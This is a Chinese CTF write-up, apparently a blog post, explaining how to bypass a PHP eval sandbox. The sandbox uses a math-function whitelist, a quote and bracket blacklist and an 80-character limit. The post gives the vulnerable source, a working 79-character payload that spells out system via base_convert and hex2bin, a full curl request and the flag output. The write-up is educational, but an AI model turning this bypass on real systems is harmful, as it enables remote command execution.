---
date: 2026-12-09 18:10:00
slug: math-whitelist-eval-getshell
categories:
  - PHP
  - Web
  - 代码执行
---

# 数学函数白名单里的 eval：一行 79 字符的 getshell

> **题目类型**：PHP 代码执行 — 函数白名单 + 禁用引号 + 长度限制
>
> **Flag**：`CTF2{cc78979d-e5c0-44dc-8316-f71278d14f8c}`

---

## 题目源码

```php
<?php
error_reporting(0);
//听说你很喜欢数学，不知道你是否爱它胜过爱flag
if(!isset($_GET['c'])){
    show_source(__FILE__);
}else{
    //例子 c=20-1
    $content = $_GET['c'];
    if (strlen($content) >= 80) {
        die("太长了不会算");
    }
    $blacklist = [' ', '\t', '\r', '\n','\'', '"', '`', '\[', '\]'];
    foreach ($blacklist as $blackitem) {
        if (preg_match('/' . $blackitem . '/m', $content)) {
            die("请不要输入奇奇怪怪的字符");
        }
    }
    //常用数学函数http://www.w3school.com.cn/php/php_ref_math.asp
    $whitelist = ['abs','acos',... 'sin','sinh','sqrt','srand','tan','tanh'];
    preg_match_all('/[a-zA-Z_\x7f-\xff][a-zA-Z_0-9\x7f-\xff]*/', $content, $used_funcs);
    foreach ($used_funcs[0] as $func) {
        if (!in_array($func, $whitelist)) {
            die("请不要输入奇奇怪怪的函数");
        }
    }
    //帮你算出答案
    eval('echo '.$content.';');
}
```

---

## 四个限制，卡死了常规思路

```
① 长度 < 80
② 不能有空格、引号、反引号、方括号
③ 出现的每个"单词"必须在上面的数学函数白名单里
④ 最后会 eval('echo ' . $content . ';')
```

**矛盾很明确：**

```
想执行命令 → 要写 system
但 system 不在白名单 → 被 ③ 拦
想用引号写 "system" 字符串 → 被 ② 拦
```

**唯一的出路是：用白名单里的函数，把 `system` 这个名字**拼**出来。**

---

## 解法：用数学函数拼出 "_GET"

### Payload

```text
?c=$pi=base_convert(37907361743,10,36)(dechex(1598506324));($$pi){pi}(($$pi){abs})&pi=system&abs=cat /flag
```

### 拆开看每一步

**① `base_convert(37907361743,10,36)` → `"hex2bin"`**

**`base_convert` 能把十进制转成 36 进制，而 36 进制用的字符集正好是 `0-9a-z`——也就是小写字母。**

**所以任何一个纯小写字母的函数名，都能用 `base_convert(十进制数, 10, 36)` 拼出来。**

```text
37907361743 转成 36 进制 = hex2bin
```

**`hex2bin` 不在白名单里，但它现在只是一个**字符串**，不是被调用的函数名，所以 ③ 检查不到它。**

**② `dechex(1598506324)` → `"5f474554"`**

```text
1598506324 的十六进制 = 5f474554
5f 47 45 54            = _  G  E  T
```

**③ `hex2bin("5f474554")` → `"_GET"`**

**于是 `$pi = "_GET"`。**

**为什么变量名叫 `$pi`？因为 `pi` 在白名单里，`$pi` 提取出来的标识符就是 `pi`，能通过 ③。**

**④ `($$pi){pi}` → `$_GET{pi}` → `$_GET['pi']`**

- `$$pi` 是可变变量：`$pi` 的值是 `"_GET"`，所以 `$$pi` 就是 `$_GET`
- `{pi}` 用**花括号**代替方括号——**因为方括号被黑名单拦了，花括号没拦**
- 数组用 `{'pi'}` 取值，等价于 `['pi']`

**⑤ `(($$pi){abs})` → `$_GET['abs']`**

**abs 也在白名单里，同理。**

**⑥ 最终 eval 展开**

```php
echo $_GET['pi']($_GET['abs']);
```

**代入参数后就是：**

```php
echo system('cat /flag');
```

---

## 为什么每个标识符都能过白名单

**`preg_match_all` 抓出来的"单词"只有这些：**

```
pi
base_convert
dechex
pi
abs
```

**全部在白名单里。**`hex2bin` 和 `_GET` 都是**运行时才拼出来的字符串**，源码里根本没出现这两个词。

**这就是这题的核心思想：白名单检查的是**源码文本**，而代码执行发生在**运行时**——两者之间有缝。**

---

## 长度正好卡在线上

```text
$pi=base_convert(37907361743,10,36)(dechex(1598506324));($$pi){pi}(($$pi){abs})
```

**79 个字符，限制是 `< 80`。差了 1 个字符就过不去。**

**这也是这类题的特点：payload 不是随便写的，是抠出来的。**

---

| 限制 | 绕过手段 |
| --- | --- |
| 禁用引号 | 用 `hex2bin` + `dechex` 拼字符串 |
| 函数白名单 | 用 `base_convert(...,10,36)` 拼出不在名单里的函数名 |
| 禁用方括号 | 用 `{key}` 花括号取数组元素 |
| 长度 < 80 | 变量名用最短的 `$pi`，不写多余空格 |
| 标识符检查 | 只出现白名单函数名，其余全是运行时字符串 |

---

??? note "完整请求"

    ```bash
    curl -s -G "http://目标/" \
      --data-urlencode 'c=$pi=base_convert(37907361743,10,36)(dechex(1598506324));($$pi){pi}(($$pi){abs})' \
      --data-urlencode 'pi=system' \
      --data-urlencode 'abs=cat /flag'
    ```

    **输出开头会多一个 `_GET`，那是 `eval` 里 `echo` 把赋值结果也打出来了，不影响。**

    ```text
    _GETCTF2{cc78979d-e5c0-44dc-8316-f71278d14f8c}
    ```

??? note "这题踩的坑"

    **① `1598506324` 是 `_GET` 不是 `_POST`**

    ```
    _GET  → 0x5f474554 → 1598506324
    _POST → 0x5f504f5354 → 409369269076
    ```

    **换一种超全局变量，数字要跟着换。**用错的话 `hex2bin` 出来是别的键名，整条链就断。

    **② 忘了方括号也被禁**

    **`$_GET['pi']` 写不出来——`[` `]` 在黑名单里。**必须用 `{pi}`。

    **③ 以为 `hex2bin` 能直接写**

    **它不在白名单里，写出来就 `die`。**必须用 `base_convert` 拼。

    **④ 变量名随便起**

    **`$a`、`$x` 都不行——`a`、`x` 不在白名单。**`pi`、`abs`、`sin` 这些才是"合法变量名"。

    **⑤ 长度超了**

    **79 是很紧的余量，多一个分号、多一个空格就 `太长了不会算`。**
